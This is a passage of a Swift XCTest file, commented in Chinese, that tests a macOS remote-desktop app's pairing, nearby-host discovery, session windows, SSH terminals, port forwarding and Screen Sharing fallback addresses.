        watchAgain()
        await expect("在附近的不用试") { runtime.model.reach.isEmpty }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 0, "看一眼通不通，不用说自己是谁")
    }

    func testAHostFoundNearbyNeedsNoAddress() async throws {
        let (runtime, host, _, _) = try await startPaired(addresses: [])
        // 自动发现给的是服务名，连上之后才知道对方的 IP。这里用网址代替服务名：系统一样要到连上才说出地址，又不用真的去广播。
        let service = NWEndpoint.url(try XCTUnwrap(URL(string: "https://127.0.0.1:\(host.port)")))
        runtime.nearbyChanged([.init(host: NearbyHost(id: host.peer.id, name: "书房的 Mac"), endpoint: service, address: nil)])
        XCTAssertEqual(runtime.model.nearby.map(\.name), ["书房的 Mac"])
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        XCTAssertEqual(runtime.model.sessions[host.peer.id]?.route?.address, "127.0.0.1", "窗口上要说得出走的是哪条路")
        await expect("记下地址，终端和应急步骤都要用") { runtime.model.hosts.first?.lastAddress == "127.0.0.1" }
    }

    /// 广播谁都能发，编号照抄就行。原来编号相同的全部一起拨，几百个就用光了描述符，真的那台也连不上。
    func testImpostorsNearbyDoNotUseUpTheConnections() async throws {
        let (runtime, host, _, _) = try await startPaired(), silent = socket(AF_INET, SOCK_STREAM, 0)
        defer { close(silent) }
        XCTAssertEqual(try XCTUnwrap(SocketAddress(host: "127.0.0.1", port: 0)).withSockaddr { Darwin.bind(silent, $0, $1) }, 0)
        // 不去接：握手由系统做完，对面不会说话。
        XCTAssertEqual(listen(silent, 1_024), 0)
        var address = sockaddr_storage(), size = socklen_t(MemoryLayout<sockaddr_storage>.size)
        withUnsafeMutablePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { _ = getsockname(silent, $0, &size) } }
        let impostor = NWEndpoint.hostPort(host: "127.0.0.1", port: try XCTUnwrap(NWEndpoint.Port(rawValue: SocketAddress(address).port)))
        runtime.nearbyChanged((0..<200).map { .init(host: NearbyHost(id: host.peer.id, name: "冒名 \($0)"), endpoint: impostor, address: nil) })
        runtime.model.perform(.connect(host.peer.id))
        await expect("照样连上") { phase(runtime, host) == .connected }
        _ = fcntl(silent, F_SETFL, O_NONBLOCK)
        var dialed = 0
        while case let connection = accept(silent, nil, nil), connection >= 0 {
            close(connection)
            dialed += 1
        }
        XCTAssertLessThanOrEqual(dialed, 8)
    }

    func testRemovingAHostClosesItsWindow() async throws {
        let (runtime, host, _, book) = try await startPaired()
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        runtime.model.perform(.removeHost(host.peer.id))
        XCTAssertTrue(runtime.model.hosts.isEmpty && runtime.model.sessions.isEmpty && book.hosts.isEmpty)
        await expect("断开") { host.status.controller == nil }
    }

    /// 每次都要重新打开的话，人会忘了它是关着的。
    func testTheClipboardChoiceIsRememberedForThatMac() async throws {
        let (runtime, host, _, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        XCTAssertNil(book[id]?.clipboard, "还没选过")
        try XCTUnwrap(runtime.model.sessions[id]).answerClipboardQuestion(shares: true)
        XCTAssertEqual(book[id]?.clipboard, ClipboardChoice(sends: true, receives: true))
        await host.server.disconnectController()
        await expect("被控机上点了断开") { phase(runtime, host) == .ended(.byHost(.stoppedAtHost)) }
        XCTAssertEqual(book[id]?.clipboard, ClipboardChoice(sends: true, receives: true), "断开不是一次选择")

        runtime.model.perform(.disconnect(id))
        runtime.model.perform(.connect(id))
        let next = try XCTUnwrap(runtime.model.sessions[id])
        XCTAssertTrue(next.sendsClipboard && next.receivesClipboard)
        next.receivesClipboard = false
        XCTAssertEqual(book[id]?.clipboard, ClipboardChoice(sends: true, receives: false))
    }

    /// 遮过一次，以后每次连上都自己遮上，直到人关掉它。
    func testCoveringTheScreenIsRememberedForThatMac() async throws {
        let calls = SystemCalls(), machine = FakeHostMachine(), cover = FakeCover(on: machine)
        let host = try await LoopbackHost.start(trusting: [calls.identity], machine: machine), book = try HostBook(url: nil), id = host.peer.id
        stops.append { await host.stop() }
        try book.add(host.peer, address: "127.0.0.1")
        let runtime = try start(calls, book: book, host: host)
        runtime.model.perform(.connect(id))
        await expect("那台能遮") { runtime.model.sessions[id]?.abilities.contains(.coversScreen) == true }
        XCTAssertNil(book[id]?.coversScreen, "还没遮过")
        try XCTUnwrap(runtime.model.sessions[id]).coverScreen(true)
        await expect("遮住了") { runtime.model.sessions[id]?.screenCover.isOn == true }
        XCTAssertTrue(cover.now.isUp)
        XCTAssertEqual(book[id]?.coversScreen, true)

        runtime.model.perform(.disconnect(id))
        await expect("锁好屏再撤") { cover.now.wasLockedAtTheEnd == [true] }
        runtime.model.perform(.connect(id))
        await expect("自己遮上") { runtime.model.sessions[id]?.screenCover.isOn == true }
        XCTAssertTrue(cover.now.isUp)
        try XCTUnwrap(runtime.model.sessions[id]).coverScreen(false)
        await expect("撤掉") { !cover.now.isUp }
        XCTAssertEqual(book[id]?.coversScreen, false)

        runtime.model.perform(.disconnect(id))
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected && host.status.controller != nil }
        await pause(300)
        XCTAssertFalse(cover.now.isUp, "关掉了就不再自己遮")
        XCTAssertEqual(cover.now.launches, 2)
    }

    /// 自己去遮、人又点了一次，都没遮上：不是他改了主意。话要一直留着，下次连上照样试，不然他以为遮着，其实敞着。
    func testFailingToCoverTheScreenIsNotAChangeOfMind() async throws {
        let before = RemoteTips.rules
        RemoteTips.rules = .inMemory()
        addTeardownBlock { @MainActor in RemoteTips.rules = before }
        let calls = SystemCalls(), machine = FakeHostMachine(), cover = FakeCover(on: machine)
        cover.state.withLock { $0.passwordSetting = .later }
        let host = try await LoopbackHost.start(trusting: [calls.identity], machine: machine), book = try HostBook(url: nil), id = host.peer.id
        stops.append { await host.stop() }
        try book.add(host.peer, address: "127.0.0.1")
        try book.update(id) { $0.coversScreen = true }
        let runtime = try start(calls, book: book, host: host)
        runtime.model.perform(.connect(id))
        var tip: RemoteTip? { calls.remoteWindow?.state.tips.current }
        func saysItIsNotCovered() -> Bool { tip?.title == "那台 Mac 的屏幕没遮住" && tip?.detail?.contains("需要密码") == true && tip?.buttons.map(\.title) == ["再试一次"] }
        await expect("自己去遮，没遮上") { saysItIsNotCovered() }
        XCTAssertEqual(book[id]?.coversScreen, true)

        let session = try XCTUnwrap(runtime.model.sessions[id])
        try XCTUnwrap(tip?.buttons.first).press()
        XCTAssertTrue(session.screenCover.isAwaited)
        await expect("又没遮上") { !session.screenCover.isAwaited && saysItIsNotCovered() }
        XCTAssertEqual(book[id]?.coversScreen, true)

        // 那边改好了，下次连上自己遮上。
        cover.state.withLock { $0.passwordSetting = .immediately }
        runtime.model.perform(.disconnect(id))
        runtime.model.perform(.connect(id))
        await expect("自己遮上") { runtime.model.sessions[id]?.screenCover.isOn == true }
        await expect("那一条走了") { tip?.title != "那台 Mac 的屏幕没遮住" }
    }

    // MARK: 远程窗口和终端

    func testTheWindowOpensOnceAndClosingItEndsTheSession() async throws {
        let (runtime, host, calls, _) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let window = try XCTUnwrap(calls.remoteWindow)
        window.showDevices?()
        XCTAssertEqual(calls.deviceListsShown, 1, "要重新配对时，从远程窗口能回到「我的 Mac」")
        window.openWebPage?(.awayFromHome)
        XCTAssertEqual(calls.opened, [WebPage.awayFromHome.url])
        XCTAssertEqual(window.window?.title, "书房的 Mac")
        runtime.model.perform(.connect(id))
        runtime.model.perform(.showWindow(id))
        XCTAssertEqual(calls.shown.map(ObjectIdentifier.init), Array(repeating: ObjectIdentifier(window), count: 3), "还是同一个窗口")

        window.close()
        XCTAssertNil(runtime.model.sessions[id])
        await expect("被控机知道人走了") { host.machine.now.locks == 1 && host.status.controller == nil }
        runtime.model.perform(.connect(id))
        XCTAssertFalse(calls.remoteWindow === window, "再连开的是新窗口")
        await expect("又连上") { phase(runtime, host) == .connected }
    }

    /// 关掉窗口马上退出应用。不等它告别完的话，那台 Mac 可能没听到，过半分钟才锁屏。
    func testQuittingRightAfterClosingAWindowWaitsForItsGoodbye() async throws {
        let (runtime, host, calls, _) = try await startPaired(), machine = host.machine
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        runtime.model.sessions[host.peer.id]?.request.mutesHost = true
        await expect("静音") { machine.now.isMuted }
        machine.arrange { $0.unmutingTakes = .milliseconds(300) }
        calls.remoteWindow?.close()
        await runtime.shutDown()
        XCTAssertFalse(machine.now.isMuted, "那台 Mac 还没收完尾，这边就退了")
    }

    /// 连着关掉两个窗口就退出应用。只等后一个告别完的话，前一台 Mac 可能没听到。
    func testQuittingRightAfterClosingTwoWindowsWaitsForBothGoodbyes() async throws {
        let (runtime, host, calls, _) = try await startPaired(), machine = host.machine
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        runtime.model.sessions[host.peer.id]?.request.mutesHost = true
        await expect("静音") { machine.now.isMuted }
        machine.arrange { $0.unmutingTakes = .milliseconds(300) }
        calls.remoteWindow?.close()
        runtime.model.perform(.connect(host.peer.id))
        calls.remoteWindow?.close()
        await runtime.shutDown()
        XCTAssertFalse(machine.now.isMuted, "前一个还没告别完，这边就退了")
    }

    func testTheShortcutSettingIsRememberedAndAppliedToOpenWindows() async throws {
        let (runtime, host, calls, _) = try await startPaired()
        XCTAssertFalse(runtime.model.capturesSystemShortcuts, "用上次存下的")
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        runtime.model.perform(.setCapturesSystemShortcuts(true))
        XCTAssertEqual(calls.savedShortcuts, [true])
        XCTAssertTrue(runtime.model.capturesSystemShortcuts)
    }

    /// 公钥交给被控机以后，终端用这把钥匙登录，只认连接时核对过的那台机器。
    func testTerminalsUseTheAuthorizedKeyAndOutliveTheWindow() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        session.perform(.authorizeTerminal)
        await expect("授权好了") { session.terminal?.isKeyAuthorized == true }
        XCTAssertEqual(host.machine.now.terminalKeys, [calls.identity.id: try calls.terminals.publicKeyLine()])

        session.perform(.openTerminal)
        let terminal = try XCTUnwrap(calls.shown.last as? TerminalWindowController)
        let arguments = calls.local.folder.appending(path: "ssh/arguments")
        try Data("echo \"$@\" > \"$dir/arguments\"; cat \"$hosts\" >> \"$dir/arguments\"; exec sleep 60".utf8).write(to: calls.local.folder.appending(path: "ssh/behavior"))
        terminal.connection.connect()
        await expect("ssh 收到的参数") { (try? String(contentsOf: arguments, encoding: .utf8))?.contains("ssh-ed25519") == true }
        let received = try String(contentsOf: arguments, encoding: .utf8)
        XCTAssertTrue(received.contains("127.0.0.1") && received.contains("peacedesk-\(calls.identity.id)") && received.contains("peacedesk-\(id)"), received)

        // 关掉画面的窗口，终端照样能重连，手填的地址也算数。
        calls.remoteWindow?.close()
        terminal.close()
        try book.update(id) { $0.lastAddress = nil }
        try FileManager.default.removeItem(at: arguments)
        runtime.model.perform(.openTerminal(id))
        let another = try XCTUnwrap(calls.shown.last as? TerminalWindowController)
        another.connection.connect()
        await expect("还能连") { FileManager.default.fileExists(atPath: arguments.path) }
        XCTAssertEqual(calls.failures, [])
    }

    /// README 让人关掉密码登录，又说 PeaceDeskHost 坏了时靠「远程登录」进去。那时画面连不上，授权过的终端必须还打得开，PeaceDesk 自己重开过也一样。
    func testTheTerminalOpensWhileTheHostAppIsDown() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil }
        runtime.model.sessions[id]?.perform(.authorizeTerminal)
        await expect("授权好了，也记下了") { book.hosts.first?.terminal?.isKeyAuthorized == true }
        let arguments = calls.local.folder.appending(path: "ssh/arguments")
        try Data("echo \"$@\" > \"$dir/arguments\"; exec sleep 60".utf8).write(to: calls.local.folder.appending(path: "ssh/behavior"))
        await host.stop()
        for runtime in [runtime, try start(calls, book: book, host: host)] {
            runtime.model.perform(.connect(id))
            // 原来连着的那个会一直重连，新开的那个一开始就连不上。
            await expect("连不上") { switch phase(runtime, host) { case .reconnecting, .ended(.unreachable): true; default: false } }
            XCTAssertEqual(calls.remoteWindow?.window?.toolbar?.items.first { $0.itemIdentifier.rawValue == "终端" }?.isEnabled, true)
            runtime.model.sessions[id]?.perform(.openTerminal)
            let terminal = try XCTUnwrap(calls.shown.last as? TerminalWindowController)
            terminal.connection.connect()
            await expect("ssh 起来了") { FileManager.default.fileExists(atPath: arguments.path) }
            terminal.close()
            try FileManager.default.removeItem(at: arguments)
        }
        XCTAssertEqual(calls.failures, [])
    }

    /// 只想看一眼日志，不用先把整个画面打开。
    func testTheTerminalOpensWithoutTheRemoteWindow() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        try book.update(id) { $0.terminal = TerminalAccess(userName: "me", hostKeys: ["ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8g"], isRemoteLoginOn: true, isKeyAuthorized: true) }
        calls.refusals.store(1, ordering: .relaxed)
        runtime.model.perform(.openTerminal(id))
        await expect("人点了取消") { calls.prompts.load(ordering: .relaxed) == 1 }
        await pause(50)
        XCTAssertTrue(calls.shown.isEmpty && calls.failures.isEmpty, "自己取消的，不用再告诉他")

        runtime.model.perform(.openTerminal(id))
        await expect("确认过就打开") { calls.shown.count == 1 }
        let terminal = try XCTUnwrap(calls.shown.first as? TerminalWindowController), arguments = calls.local.folder.appending(path: "ssh/arguments")
        XCTAssertTrue(runtime.model.sessions.isEmpty)
        try Data("echo \"$@\" > \"$dir/arguments\"; exec sleep 60".utf8).write(to: calls.local.folder.appending(path: "ssh/behavior"))
        terminal.connection.connect()
        await expect("ssh 起来了") { (try? String(contentsOf: arguments, encoding: .utf8))?.contains("peacedesk-\(calls.identity.id)") == true }

        runtime.model.perform(.openTerminal(id))
        XCTAssertEqual(calls.shown.map(ObjectIdentifier.init), Array(repeating: ObjectIdentifier(terminal), count: 2), "已经开着的带到前面，要新的用 ⌘T")
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 2)
    }

    // MARK: 端口映射

    /// 从远程窗口和「我的 Mac」打开的是同一个面板。映射记在那台 Mac 名下，授权好了自己连上，退出应用时 ssh 跟着退出。
    func testForwardedPortsAreRememberedForThatMacAndEndWithTheApp() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id, folder = calls.local.folder.appending(path: "ssh")
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil }
        runtime.model.sessions[id]?.perform(.showPorts)
        let panel = try XCTUnwrap(calls.shown.last as? PortsWindowController), ports = panel.model
        runtime.model.perform(.showPorts(id))
        XCTAssertTrue(calls.shown.last === panel)

        let web = PortMapping(port: 3_000, localPort: try StandInPort.free())
        ports.perform(.save([web]))
        XCTAssertEqual(book[id]?.portMappings, [web])
        await expect("还差授权") { ports.mappings == [web] && ports.obstacle == .notAuthorized(opensTerminal: false) }
        try TerminalStandIn.write("echo \"$@\" > \"$dir/arguments\"; echo $$ > \"$dir/pid\"; : >> \"$log\"; echo \(PortForwarding.readySign); exec sleep 60", for: calls.terminals.agent())
        ports.perform(.authorize)
        await expect("授权好自己连上") { ports.link == .connected }
        let arguments = try String(contentsOf: folder.appending(path: "arguments"), encoding: .utf8)
        XCTAssertTrue(arguments.contains("-L 127.0.0.1:\(web.localPort):localhost:3000 ") && arguments.contains("peacedesk-\(calls.identity.id)-ports"), arguments)
        ports.perform(.open(try XCTUnwrap(ports.url(of: web))))
        XCTAssertEqual(calls.opened.map(\.absoluteString), ["http://localhost:\(web.localPort)"])

        let ssh = try XCTUnwrap(pid_t(String(contentsOf: folder.appending(path: "pid"), encoding: .utf8).trimmingCharacters(in: .whitespacesAndNewlines)))
        await runtime.shutDown()
        await expect("ssh 退出") { kill(ssh, 0) != 0 }
    }

    /// 那台 Mac 从没开过「远程登录」，就还没有 SSH 的公钥。先要指纹、再开窗口，人只会看着它一遍遍重连，不知道该去打开什么。
    func testWithoutRemoteLoginItSaysWhatToTurnOn() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        try book.update(id) { $0.terminal = TerminalAccess(userName: "me", hostKeys: [], isRemoteLoginOn: false, isKeyAuthorized: false) }
        runtime.model.perform(.openTerminal(id))
        await pause(50)
        XCTAssertTrue(calls.shown.isEmpty)
        XCTAssertEqual(calls.failures.map { $0.contains("「远程登录」") }, [true], "\(calls.failures)")
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 0)
    }

    // MARK: 配对

    func testPairingThenConnectingAsksForTheFingerprintOnce() async throws {
        let calls = SystemCalls(), host = try await LoopbackHost.start(trusting: [])
        stops.append { await host.stop() }
        let desk = try host.pairingDesk()
        stops.append { desk.close() }
        let opened = await desk.open()
        let runtime = try start(calls, host: host, pairingPort: XCTUnwrap(opened))
        runtime.model.perform(.startPairing(address: "127.0.0.1"))
        await expect("两边都显示数字") {
            if case .comparing = runtime.model.pairing, case .comparing = desk.state { true } else { false }
        }
        runtime.model.perform(.answerPairing(matches: true))
        await desk.answer(matches: true)
        await expect("配对好") { runtime.model.pairing == .paired(host.peer.id, hostName: "书房的 Mac") }
        XCTAssertEqual(runtime.model.hosts.map(\.addresses), [["127.0.0.1"]])
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1)
    }

    /// 点了配对再走到另一台前面，配好可能是好几分钟以后的事，那时刚才的指纹已经不作数了。配好就直接连上，不能又弹一次。
    func testConnectingRightAfterASlowPairingNeedsNoSecondFingerprint() async throws {
        let calls = SystemCalls(), host = try await LoopbackHost.start(trusting: [])
        stops.append { await host.stop() }
        let desk = try host.pairingDesk()
        stops.append { desk.close() }
        let opened = await desk.open()
        let runtime = try start(calls, host: host, pairingPort: XCTUnwrap(opened), identityLasts: .seconds(2))
        runtime.model.perform(.startPairing(address: "127.0.0.1"))
        await expect("两边都显示数字") {
            if case .comparing = runtime.model.pairing, case .comparing = desk.state { true } else { false }
        }
        await pause(2_100)
        runtime.model.perform(.answerPairing(matches: true))
        await desk.answer(matches: true)
        await expect("配对好") { runtime.model.pairing == .paired(host.peer.id, hostName: "书房的 Mac") }
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1)
    }

    /// 那台 Mac 取消过配对，窗口停在「去重新配对」。配好以后还留着它的话，列表里会一直说要重新配对。
    func testPairingAgainClosesTheWindowThatAskedForIt() async throws {
        let calls = SystemCalls(), host = try await LoopbackHost.start(trusting: []), id = host.peer.id
        stops.append { await host.stop() }
        let desk = try host.pairingDesk()
        stops.append { desk.close() }
        let opened = await desk.open(), book = try HostBook(url: nil)
        try book.add(host.peer, address: "127.0.0.1")
        let runtime = try start(calls, book: book, host: host, pairingPort: XCTUnwrap(opened))
        runtime.model.perform(.connect(id))
        await expect("它不认这台 Mac，关掉窗口也记得") { phase(runtime, host) == .ended(.refused) && runtime.model.hosts.first?.needsPairing == true }

        runtime.model.perform(.startPairing(address: "127.0.0.1"))
        await expect("两边都显示数字") {
            if case .comparing = runtime.model.pairing, case .comparing = desk.state { true } else { false }
        }
        runtime.model.perform(.answerPairing(matches: true))
        await desk.answer(matches: true)
        await expect("配对好") { runtime.model.pairing == .paired(id, hostName: "书房的 Mac") }
        XCTAssertNil(runtime.model.sessions[id])
        XCTAssertNotEqual(runtime.model.hosts.first?.needsPairing, true)
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
    }

    /// 列表里显示的是电脑名字，常带空格和中文，不能拿它当地址。
    func testPairingFromTheNearbyListNeedsNoAddress() async throws {
        let calls = SystemCalls(), host = try await LoopbackHost.start(trusting: [])
        stops.append { await host.stop() }
        let desk = try host.pairingDesk()
        stops.append { desk.close() }
        let opened = await desk.open()
        let runtime = try start(calls, host: host, pairingPort: XCTUnwrap(opened))
        let nearby = NearbyHost(id: host.peer.id, name: "书房 的 Mac")
        runtime.nearbyChanged([.init(host: nearby, endpoint: host.endpoint, address: nil)])
        runtime.model.perform(.startPairingNearby(nearby.id))
        await expect("说明要自己填") { if case .failed(let reason) = runtime.model.pairing { reason.contains("填") } else { false } }

        runtime.nearbyChanged([.init(host: nearby, endpoint: host.endpoint, address: "127.0.0.1")])
        runtime.model.perform(.startPairingNearby(nearby.id))
        await expect("两边都显示数字") {
            if case .comparing = runtime.model.pairing, case .comparing = desk.state { true } else { false }
        }
        runtime.model.perform(.answerPairing(matches: true))
        await desk.answer(matches: true)
        await expect("配对好，地址也记下了") { runtime.model.hosts.map(\.addresses) == [["127.0.0.1"]] }
    }

    /// 两个应用都装着的 Mac，附近的里面有它自己。两台的名字常常只差一个编号，点错了就一直等；真配成了，就是自己控制自己。
    func testThisMacIsNotAmongTheMacsNearby() throws {
        let runtime = try start(SystemCalls()), itself = NearbyHost(id: try DeviceIdentity.temporary().id, name: "MacBook Pro"), other = NearbyHost(id: try DeviceIdentity.temporary().id, name: "MacBook Pro")
        func found(_ host: NearbyHost, _ address: String?) -> NearbyHostBrowser.Found { .init(host: host, endpoint: .hostPort(host: "127.0.0.1", port: 1), address: address) }
        runtime.nearbyChanged([found(itself, "macbook-pro.local"), found(other, "macbook-pro-2.local")], ownName: "macbook-pro")
        XCTAssertEqual(runtime.model.nearby, [other])
        for ownName in ["macbook-pro", nil] {
            runtime.nearbyChanged([found(other, nil)], ownName: ownName)
            XCTAssertEqual(runtime.model.nearby, [other], "没报名字的，说不准是谁")
        }
    }

    // MARK: 应急

    func testEmergencyLinksUseTheKnownUserAndAddress() async throws {
        let (runtime, host, calls, book) = try await startPaired(addresses: ["mini.local"])
        try book.update(host.peer.id) { ($0.lastAddress, $0.terminal) = ("fe80::1%en0", terminal(of: "me")) }
        runtime.model.perform(.openScreenSharing(host.peer.id))
        await expect("用户名只给 ssh：换了地方，这个地址上可能是别人的机器") { calls.opened.map(\.absoluteString) == ["vnc://mini.local"] }
        runtime.model.perform(.copyUnlockCommand(host.peer.id))
        XCTAssertEqual(calls.copied, ["ssh me@mini.local"])
        // 地址里的端口是 PeaceDesk 的，「屏幕共享」和 ssh 用它们自己的。
        try book.update(host.peer.id) { ($0.lastAddress, $0.addresses) = (nil, ["[fd7a::1]:7790"]) }
        runtime.model.perform(.openScreenSharing(host.peer.id))
        await expect("IPv6") { calls.opened.last?.absoluteString == "vnc://[fd7a::1]" }
        runtime.model.perform(.copyUnlockCommand(host.peer.id))
        XCTAssertEqual(calls.copied.last, "ssh me@fd7a::1")
        // 只剩带网卡编号的那种，也得是个像样的网址。
        try book.update(host.peer.id) { ($0.lastAddress, $0.addresses) = ("fe80::1%en0", []) }
        runtime.model.perform(.openScreenSharing(host.peer.id))
        await expect("带网卡编号的") { calls.opened.last?.absoluteString == "vnc://[fe80::1%25en0]" }

        // 家里的和私有网络的都有。人在外面时家里的连不上；解锁磁盘只能在家里做，那时私有网络也还没运行。
        try book.update(host.peer.id) { ($0.lastAddress, $0.addresses) = ("192.0.2.10", ["mini.local", "100.64.0.12"]) }
        runtime.model.perform(.openScreenSharing(host.peer.id))
        await expect("私有网络的") { calls.opened.last?.absoluteString == "vnc://100.64.0.12" }
        runtime.model.perform(.copyUnlockCommand(host.peer.id))
        XCTAssertEqual(calls.copied.last, "ssh me@192.0.2.10")
        // 和它在同一个网段里时，用这个网段的。
        try book.update(host.peer.id) { ($0.lastAddress, $0.addresses) = ("mini.example.net", ["127.0.0.1"]) }
        runtime.model.perform(.openScreenSharing(host.peer.id))
        await expect("同一个网段的") { calls.opened.last?.absoluteString == "vnc://127.0.0.1" }
        calls.copied = []

        try book.update(host.peer.id) { ($0.lastAddress, $0.addresses) = (nil, []) }
        runtime.model.perform(.copyUnlockCommand(host.peer.id))
        XCTAssertEqual(calls.failures.count, 1)
        XCTAssertEqual(calls.copied, [])
    }

    /// 在外面时，眼前的 Wi-Fi 可能和家里是同一个网段（127.0.0.5 代替家里那个地址），光看地址会选错。画面正走着的那个是通的。
    func testScreenSharingUsesTheAddressThePictureRunsOn() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("连上，也记下了用户名") { phase(runtime, host) == .connected && book.hosts.first?.terminal != nil && book.hosts.first?.lastConnectedAt != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        func opened(route: ConnectionRoute, _ phase: ConnectionPhase = .connected) async -> String? {
            (session.route, session.phase) = (route, phase)
            let before = calls.opened.count
            session.perform(.openScreenSharing)
            await expect("打开") { calls.opened.count == before + 1 }
            return calls.opened.last?.absoluteString
        }
        try book.update(id) { ($0.lastAddress, $0.addresses) = ("100.64.0.12", ["127.0.0.5", "100.64.0.12"]) }
        var address = await opened(route: .init(kind: .privateNetwork, address: "100.64.0.12"))
        XCTAssertEqual(address, "vnc://100.64.0.12")
        address = await opened(route: .init(kind: .localNetwork, address: "fe80::1%en0"))
        XCTAssertEqual(address, "vnc://127.0.0.5", "带网卡编号的只有 ssh 认得")
        address = await opened(route: .init(kind: .privateNetwork, address: "100.64.0.12"), .reconnecting(since: .now))
        XCTAssertEqual(address, "vnc://127.0.0.5", "断线以后，上一个地方的地址不一定还能用")
    }

    /// 没连着的时候：家里的地址在别处是别人的机器，私有网络的只属于它。可是它重启后停在登录窗口时，私有网络还没连上，在家只有局域网的能用。
    func testWithoutAConnectionScreenSharingUsesThePrivateNetworkWhenItAnswers() async throws {
        for (echo, isOnPrivateNetwork, expected, knockedAddress) in [(HostInspector.Echo.answers, true, "100.64.0.12", "100.64.0.12"), (.silent, true, "127.0.0.5", "100.64.0.12"), (.answers, false, "127.0.0.5", "127.0.0.5")] {
            let knocked = Mutex<[NWEndpoint]>([]), inspector = HostInspector(knock: { endpoint in
                knocked.withLock { $0.append(endpoint) }
                return echo
            }, isOffline: { false }, isOnPrivateNetwork: { isOnPrivateNetwork })
            let (runtime, host, calls, book) = try await startPaired(inspector: inspector)
            try book.update(host.peer.id) { ($0.lastAddress, $0.addresses, $0.terminal) = ("100.64.0.12", ["127.0.0.5", "100.64.0.12"], terminal(of: "me")) }
            runtime.model.perform(.openScreenSharing(host.peer.id))
            await expect("打开") { calls.opened.count == 1 }
            XCTAssertEqual(calls.opened.first?.absoluteString, "vnc://\(expected)", "\(echo)")
            XCTAssertEqual(knocked.withLock { $0 }, [.hostPort(host: NWEndpoint.Host(knockedAddress), port: 5_900)], "只在点的那一刻敲，只敲它自己的")
        }
    }

    /// 「屏幕共享」没开的时候，照样打开只会看到系统说连不上，人还是不知道为什么。没有回音的说明不了什么，照旧打开。
    func testScreenSharingThatIsOffIsSaidInsteadOfOpened() async throws {
        let echo = Mutex(HostInspector.Echo.refused), knocked = Mutex<[NWEndpoint]>([])
        let (runtime, host, calls, book) = try await startPaired(inspector: Self.inspector { endpoint in
            knocked.withLock { $0.append(endpoint) }
            return echo.withLock { $0 }
        }), id = host.peer.id, reason = "那台 Mac 的「屏幕共享」没开，从这里进不去。要到它前面，在「系统设置 → 通用 → 共享」里打开，只允许你自己的账号。"
        // 在「我的 Mac」里点的，弹框说。家里的、私有网络里的都一样。
        for (addresses, address) in [(["127.0.0.5"], "127.0.0.5"), (["127.0.0.5", "100.64.0.12"], "100.64.0.12"), (["100.64.0.12"], "100.64.0.12")] {
            try book.update(id) { ($0.lastAddress, $0.addresses) = (nil, addresses) }
            runtime.model.perform(.openScreenSharing(id))
            await expect("说了") { !calls.failures.isEmpty }
            XCTAssertEqual(calls.failures, [reason])
            calls.failures = []
            XCTAssertEqual(knocked.withLock { exchange(&$0, with: []) }, [.hostPort(host: NWEndpoint.Host(address), port: 5_900)])
        }
        // 在远程窗口里点的，就在那里说，不弹框。
        try book.update(id) { $0.addresses = ["127.0.0.1"] }
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        // 连上之前敲过的不算：那是在查为什么连不上。
        knocked.withLock { $0 = [] }
        session.perform(.openScreenSharing)
        await expect("在窗口里说了") { session.notice == reason }
        await pause(50)
        XCTAssertEqual(calls.failures, [])
        XCTAssertEqual(calls.opened, [], "没开就不去打开")

        echo.withLock { $0 = .silent }
        session.perform(.openScreenSharing)
        await expect("照旧打开") { calls.opened.map(\.absoluteString) == ["vnc://127.0.0.1"] }
        XCTAssertEqual(knocked.withLock { $0 }, Array(repeating: .hostPort(host: "127.0.0.1", port: 5_900), count: 2), "点一次才敲一次")
    }

    /// 人不在家，这台 Mac 也没连着私有网络：记着的地址在这里都不是它。公司的防火墙会替它们回一句「拒绝」，信了就会叫人白跑一趟去打开本来就开着的「屏幕共享」。
    func testARefusalFromAnAddressThatIsNotItsOwnHereMeansNothing() async throws {
        let knocks = Atomic(0)
        let (runtime, host, calls, book) = try await startPaired(inspector: HostInspector(knock: { _ in
            knocks.add(1, ordering: .relaxed)
            return .refused
        }, isOffline: { false }, isOnPrivateNetwork: { false }))
        for address in ["192.0.2.10", "100.64.0.12"] {
            try book.update(host.peer.id) { ($0.lastAddress, $0.addresses) = (nil, [address]) }
            calls.opened = []
            runtime.model.perform(.openScreenSharing(host.peer.id))
